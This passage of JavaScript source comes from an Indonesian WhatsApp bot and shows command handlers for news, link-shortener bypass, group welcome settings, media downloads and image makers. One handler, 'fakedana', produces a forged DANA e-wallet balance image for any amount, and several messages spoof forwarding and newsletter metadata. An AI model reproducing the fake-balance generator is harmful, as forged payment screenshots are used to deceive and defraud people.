              footer: { text: `✦ sᴜᴀʀᴀ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TRIBUN ] -----------------------\\

      case 'tribun': {
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/berita/tribun?apikey=${cukiApiKey}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const results = response.data.data || []
            if (results.length === 0) {
              return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ʙᴇʀɪᴛᴀ ᴛᴇʀʙᴀʀᴜ ꜱᴀᴀᴛ ɪɴɪ.', msg)
            }

            const topNews = results[0]
            const sections = [
              {
                title: '✦ 𝗱𝗮𝗳𝘁𝗮𝗿 𝗯𝗲𝗿𝗶𝘁𝗮 𝘁𝗲𝗿𝗯𝗮𝗿𝘂',
                highlight_label: 'ʙᴀᴄᴀ',
                rows: results.slice(0, 10).map((news) => ({
                  title: `📰 𝗧𝗿𝗶𝗯𝘂𝗻 𝗡𝗲𝘄𝘀`,
                  id: `${config.prefix}bacaberita ${news.link}`,
                  description: news.title.slice(0, 60) + '...'
                }))
              }
            ]

            let beritaText = `> 乂 *𝗧𝗥𝗜𝗕𝗨𝗡\n\n`
            beritaText += `╭─[ ✦ *ʜᴇᴀᴅʟɪɴᴇ ɴᴇᴡꜱ* ]\n`
            results.slice(0, 5).forEach((news, idx) => {
              beritaText += `│ ⬡ [${idx + 1}] ${news.title}\n`
            })
            beritaText += `╰─⬣\n\n`
            beritaText += `ᴘɪʟɪʜ ʙᴇʀɪᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪʙᴀᴄᴀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ, ʙᴏᴛ ᴀᴋᴀɴ ᴍᴇɴɢᴀᴍʙɪʟ ᴅᴀɴ ᴍᴇʀᴇᴋᴀᴘ ɪꜱɪ ʙᴇʀɪᴛᴀɴʏᴀ ʟᴀɴɢꜱᴜɴɢ ᴋᴇ ꜱɪɴɪ.`

            let dynamicHeader = null
            try {
              const mediaObj = await prepareWAMessageMedia(
                { image: { url: topNews.image_thumbnail } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObj && mediaObj.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObj.imageMessage
                }
              }
            } catch (e) {}

            const interactiveBerita = {
              body: { text: beritaText.trim() },
              footer: { text: `✦ ᴛʀɪʙᴜɴ ɴᴇᴡs ʀᴇᴀᴅᴇʀ sʏsᴛᴇᴍ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  bottom_sheet: {
                    in_thread_buttons_limit: 2,
                    divider_indices: [],
                    list_title: '乂 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                    button_title: '📰 𝗕𝗔𝗖𝗔 𝗕𝗘𝗥𝗜𝗧𝗔'
                  }
                }),
                buttons: [
                  {
                    name: 'single_select',
                    buttonParamsJson: JSON.stringify({
                      title: '📰 𝗣𝗜𝗟𝗜𝗛 𝗕𝗘𝗥𝗜𝗧𝗔',
                      sections
                    })
                  }
                ]
              }
            }

            const msgBerita = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBerita
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })

            await sock.relayMessage(jid, msgBerita.message, { messageId: msgBerita.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BYPASS / BYPASSLINK ] -----------------------\\

      case 'bypass':
      case 'bypasslink': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ʏᴀɴɢ ᴍᴀᴜ ᴅɪʙʏᴘᴀꜱꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʙʏᴘᴀꜱꜱ ʜᴛᴛᴘꜱ://ʟɪɴᴋᴠᴇʀᴛɪꜱᴇ.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴘᴀᴋᴀɪ ʜᴛᴛᴘ/ʜᴛᴛᴘꜱ.', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/bypass/bypass-v1?apikey=${cukiApiKey}&url=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const originalUrl = response.data.data.originalUrl
            const bypassedUrl = response.data.data.bypassedUrl
            let bypassText = `> 乂 *𝗕𝗬𝗣𝗔𝗦𝗦\n\n`
            bypassText += `╭─[ ✦ *ʜᴀꜱɪʟ ʙʏᴘᴀꜱꜱ* ]\n`
            bypassText += `│ ⬡ ᴏʀɪɢɪɴᴀʟ : ${originalUrl}\n`
            bypassText += `│ ⬡ ʙʏᴘᴀꜱꜱᴇᴅ : ${bypassedUrl}\n`
            bypassText += `╰─⬣\n\n`
            bypassText += `> ⬡ ɴɪʜ ʟɪɴᴋ ʟᴜ ᴜᴅᴀʜ ɢᴡ ʙʏᴘᴀꜱꜱ, ʟᴀɴɢꜱᴜɴɢ ᴋʟɪᴋ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ʙᴜᴀᴛ ʙᴜᴋᴀ ᴀᴛᴀᴜ ᴄᴏᴘʏ.`
            const interactiveBypass = {
              body: { text: bypassText.trim() },
              footer: { text: `✦ ʙʏᴘᴀss sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ʙᴜᴋᴀ ʟɪɴᴋ ʙʏᴘᴀꜱꜱ`,
                      url: bypassedUrl,
                      merchant_url: bypassedUrl
                    })
                  },
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ʟɪɴᴋ`,
                      id: "copy_link_bypass",
                      copy_code: bypassedUrl
                    })
                  }
                ]
              }
            }
            const msgBypass = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveBypass
                }
              }
            }, { quoted: fakeEventCombo, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgBypass.message, { messageId: msgBypass.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ WELCOME ] -----------------------\\

      case 'welcome': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoWelcome = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoWelcome) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoWelcome.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)

        const { statusWelcomeGrup, ubahStatusWelcomeGrup } = await import('./database/welcome.js')
        const argumenPerintahWelcomeGrup = text.trim().toLowerCase()

        if (argumenPerintahWelcomeGrup === 'on') {
          await ubahStatusWelcomeGrup(jid, true)
          await reply(sock, jid, '> ✅ ᴡᴇʟᴄᴏᴍᴇ ꜱᴜᴅᴀʜ `ᴅɪᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else if (argumenPerintahWelcomeGrup === 'off') {
          await ubahStatusWelcomeGrup(jid, false)
          await reply(sock, jid, '> ❌ ᴡᴇʟᴄᴏᴍᴇ ꜱᴜᴅᴀʜ `ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else {
          const statusWelcomeSaatIniGrup = await statusWelcomeGrup(jid)
          const teksStatusWelcomeSaatIni = statusWelcomeSaatIniGrup ? 'ᴀᴋᴛɪꜰ ✅' : 'ɴᴏɴᴀᴋᴛɪꜰ ❌'

          const pesanInteraktifWelcomeGrup = {
            body: { text: `> 乂 *𝗪𝗘𝗟𝗖𝗢𝗠𝗘 𝗚𝗥𝗢𝗨𝗣*\n\n╭─[ ✦ *𝗦𝗧𝗔𝗧𝗨𝗦* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${teksStatusWelcomeSaatIni}\`\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴜʙᴀʜ ᴘᴇɴɢᴀᴛᴜʀᴀɴ ᴡᴇʟᴄᴏᴍᴇ ᴅɪ ɢʀᴜᴘ ɪɴɪ.` },
            footer: { text: '𝗘𝗟𝗬𝗡𝗡 𝗔𝗜' },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}welcome on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}welcome off` }) }
              ]
            }
          }

          const pesanKirimWelcomeGrup = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: pesanInteraktifWelcomeGrup
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })

          await sock.relayMessage(jid, pesanKirimWelcomeGrup.message, { messageId: pesanKirimWelcomeGrup.key.id })
          await reactDone()
        }
        break
      }

         //---------------------[ CARBON ] -----------------------\\

         case 'carbon': {
        const quotedMsgCarbon = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedTextCarbon = quotedMsgCarbon ? (quotedMsgCarbon.conversation || quotedMsgCarbon.extendedTextMessage?.text || '') : ''
        const textCarbon = text || quotedTextCarbon
        if (!textCarbon) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴏᴅᴇ ᴀᴛᴀᴜ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ɢᴀᴍʙᴀʀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴀʀʙᴏɴ ᴄᴏɴꜱᴏʟᴇ.ʟᴏɢ("ʜᴀʟᴏ")`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/canvas/carbon?apikey=${cukiApiKey}&code=${encodeURIComponent(textCarbon)}&theme=seti`)
          if (response.data && response.data.statusCode === 200) {
            const resultUrl = response.data.results.url
            await sendImage(sock, jid, resultUrl, `> 乂 *ᴄᴀʀʙᴏɴ\n> ᴛʜᴇᴍᴇ : \`${response.data.results.themeName}\``, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ DISCORDCALL ] -----------------------\\

            case 'discordcall': {
        const _msgValsDC = Object.values(msg.message || {})
        const ctxInfoDC = _msgValsDC.map(v => v?.contextInfo).find(c => c?.quotedMessage) || {}
        const quotedDC = ctxInfoDC?.quotedMessage || null
        let avatar1DC = ''
        let avatar2DC = ''
        let name1DC = ''
        let name2DC = ''
        let sleepCallDC = 'false'
        if (quotedDC && (quotedDC.imageMessage || quotedDC.documentMessage?.mimetype?.includes('image'))) {
          const { downloadContentFromMessage } = await import('elynn-baileys')
          const stream = await downloadContentFromMessage(quotedDC.imageMessage || quotedDC.documentMessage, 'image')
          let buffer = Buffer.from([])
          for await (const chunk of stream) { buffer = Buffer.concat([buffer, chunk]) }
          avatar1DC = await uploadToImgBB(buffer)
          const parts = text.split('|').map(s => s.trim())
          name1DC = parts[0] || 'User 1'
          name2DC = parts[1] || 'User 2'
          sleepCallDC = parts[2] || 'false'
          avatar2DC = parts[3] || 'https://i.pravatar.cc/300'
        } else {
          const parts = text.split('|').map(s => s.trim())
          name1DC = parts[0]
          name2DC = parts[1]
          sleepCallDC = parts[2] || 'false'
          avatar1DC = parts[3]
          avatar2DC = parts[4]
        }
        if (!name1DC || !name2DC || !avatar1DC || !avatar2DC) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴅɪꜱᴄᴏʀᴅᴄᴀʟʟ ɴᴀᴍᴀ1 | ɴᴀᴍᴀ2 | ꜰᴀʟꜱᴇ | ᴜʀʟ1 | ᴜʀʟ2`\n> ⬡ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴜɴᴛᴜᴋ ᴀᴠᴀᴛᴀʀ 1 : `.ᴅɪꜱᴄᴏʀᴅᴄᴀʟʟ ɴᴀᴍᴀ1 | ɴᴀᴍᴀ2 | ꜰᴀʟꜱᴇ | ᴜʀʟ_ᴀᴠᴀᴛᴀʀ2`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/maker/discordcall?apikey=${cukiApiKey}&avatar1=${encodeURIComponent(avatar1DC)}&avatar2=${encodeURIComponent(avatar2DC)}&name1=${encodeURIComponent(name1DC)}&name2=${encodeURIComponent(name2DC)}&sleepCall=${encodeURIComponent(sleepCallDC)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ᴅɪꜱᴄᴏʀᴅ ᴄᴀʟʟ — ᴍᴀᴋᴇʀ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ FAKEDANA ] -----------------------\\

case 'fakedana': {
  if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴏᴍɪɴᴀʟ ꜱᴀʟᴅᴏ ᴅᴀɴᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜰᴀᴋᴇᴅᴀɴᴀ 1000000`', msg)
  try {
    const apiUrl = `https://api.cuki.biz.id/api/maker/fakedana?apikey=${cukiApiKey}&nominal=${encodeURIComponent(text.trim())}`

    const rich = new AIRich(sock)
    rich.setTitle(`𝗲𝗹𝘆𝗻𝗻 𝗮𝗶`)
    rich.setFooter(`ꜰᴀᴋᴇ ᴅᴀɴᴀ — ᴇʟʏɴɴ`)
    rich.addText(`> 乂 ꜰᴀᴋᴇ ᴅᴀɴᴀ\n> ⬡ ɴᴏᴍɪɴᴀʟ : \`Rp ${text.trim()}\``)
    rich.addImage(apiUrl)
    rich.addTip(`ᴘᴏᴡᴇʀᴇᴅ ʙʏ ᴇʟʏɴɴ ᴀɪ`)

    await rich.send(jid, { quoted: msg })
  } catch (err) {
    logError(cmd, err, pushname, sender, jid, body)
    const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
    await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
  }
  await reactDone()
  break
}

            //---------------------[ NPM / NPMCHECK ] -----------------------\\

            case 'npm':
      case 'npmcheck': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴘᴀᴄᴋᴀɢᴇ ɴᴘᴍ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ɴᴘᴍ ᴇʟʏɴɴ-ʙᴀɪʟᴇʏꜱ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/check/npm?apikey=${cukiApiKey}&packageName=${encodeURIComponent(text.trim())}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const data = response.data.data
            let npmText = `> 乂 *ɴᴘᴍ\n\n`
            npmText += `╭─[ ✦ *ᴘᴀᴄᴋᴀɢᴇ ɪɴꜰᴏ* ]\n`
            npmText += `│ ⬡ ɴᴀᴍᴀ : \`${data.name}\`\n`
            npmText += `│ ⬡ ᴠᴇʀꜱɪ ᴛᴇʀʙᴀʀᴜ : \`${data.versionLatest}\`\n`
            npmText += `│ ⬡ ᴠᴇʀꜱɪ ᴘᴜʙʟɪꜱʜ : \`${data.versionPublish}\`\n`
            npmText += `│ ⬡ ᴛᴏᴛᴀʟ ᴜᴘᴅᴀᴛᴇ : \`${data.versionUpdate}x\`\n`
            npmText += `│ ⬡ ᴅᴇᴘᴇɴᴅᴇɴᴄɪᴇꜱ : \`${data.latestDependencies}\`\n`
            npmText += `│ ⬡ ᴡᴀᴋᴛᴜ ᴘᴜʙʟɪꜱʜ : \`${data.publishTime}\`\n`
            npmText += `│ ⬡ ᴜᴘᴅᴀᴛᴇ ᴛᴇʀᴀᴋʜɪʀ : \`${data.latestPublishTime}\`\n`
            npmText += `╰─⬣`
            await reply(sock, jid, npmText, msg)
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ AIO / DOWNLOAD ] -----------------------\\

      case 'aio':
      case 'download': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ʟɪɴᴋ ᴠɪᴅᴇᴏ/ᴍᴇᴅɪᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴀɪᴏ ʜᴛᴛᴘꜱ://x.ᴄᴏᴍ/...`', msg)
        if (!text.startsWith('http')) return reply(sock, jid, '> ⬣ ʟɪɴᴋ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ, ᴘᴀꜱᴛɪᴋᴀɴ ᴍᴇɴɢɢᴜɴᴀᴋᴀɴ ʜᴛᴛᴘ/ʜᴛᴛᴘꜱ.', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/downloader/aio?apikey=${cukiApiKey}&url=${encodeURIComponent(text.trim())}`)
          if (response.data && response.data.statusCode === 200 && response.data.success) {
            const data = response.data.data
            const medias = data.medias || []
            if (medias.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴍᴇᴅɪᴀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴅᴀʀɪ ʟɪɴᴋ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            const media = medias[0]
            const mediaUrl = media.url
            let aioText = `> 乂 *𝗔𝗜𝗢\n\n`
            aioText += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴍᴇᴅɪᴀ* ]\n`
            aioText += `│ ⬡ ꜱᴜᴍʙᴇʀ : \`${data.source.toUpperCase()}\`\n`
            aioText += `│ ⬡ ᴀᴜᴛʜᴏʀ : \`${data.author}\`\n`
            aioText += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${media.duration || data.duration || 0} ᴅᴇᴛɪᴋ\`\n`
            aioText += `│ ⬡ ʀᴇꜱᴏʟᴜꜱɪ : \`${media.resolution || media.quality || 'Unknown'}\`\n`
            aioText += `│ ⬡ ꜰᴏʀᴍᴀᴛ : \`${media.extension || 'mp4'}\`\n`
            aioText += `╰─⬣\n\n`
            if (data.title) {
              aioText += `╭─[ ✦ *ᴄᴀᴘᴛɪᴏɴ* ]\n│ ${data.title.split('\n').join('\n│ ')}\n╰─⬣`
            }
            let dynamicHeader = null
            if (media.type === 'video' || media.extension === 'mp4') {
              const mediaObjAio = await prepareWAMessageMedia(
                { video: { url: mediaUrl } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObjAio && mediaObjAio.videoMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  videoMessage: mediaObjAio.videoMessage
                }
              }
            } else {
              const mediaObjAio = await prepareWAMessageMedia(
                { image: { url: media.thumbnail || mediaUrl } },
                { upload: sock.waUploadToServer }
              )
              if (mediaObjAio && mediaObjAio.imageMessage) {
                dynamicHeader = {
                  title: '',
                  subtitle: '',
                  hasMediaAttachment: true,
                  imageMessage: mediaObjAio.imageMessage
                }
              }
            }
            const interactiveAio = {
              body: { text: aioText.trim() },
              footer: { text: `✦ ᴀɪᴏ ᴀʟʟ-ɪɴ-ᴏɴᴇ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ` },
              ...(dynamicHeader ? { header: dynamicHeader } : {}),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                messageParamsJson: JSON.stringify({
                  limited_time_offer: {
                    text: `📥 ᴅᴏᴡɴʟᴏᴀᴅ ʙᴇʀʜᴀꜱɪʟ - ${data.source.toUpperCase()}`,
                    url: mediaUrl,
                    copy_code: `AIO-DOWNLOAD`,
                    expiration_time: Date.now() + 86400000
                  }
                }),
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ʙᴜᴋᴀ ꜱᴜᴍʙᴇʀ ᴀꜱʟɪ`,
                      url: data.url,
                      merchant_url: data.url
                    })
                  },
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ʟɪɴᴋ ᴅᴏᴡɴʟᴏᴀᴅ (ʙʀᴏᴡꜱᴇʀ)`,
                      url: mediaUrl,
                      merchant_url: mediaUrl
                    })
                  },
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴄᴏᴘʏ ʟɪɴᴋ ᴍᴇᴅɪᴀ`,
                      id: "copy_link_aio",
                      copy_code: mediaUrl
                    })
                  }
                ]
              }
            }
            const msgAio = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: interactiveAio
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, msgAio.message, { messageId: msgAio.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ DOUYIN / DOUYINDL ] -----------------------\\

            case 'douyin':
      case 'douyindl': {
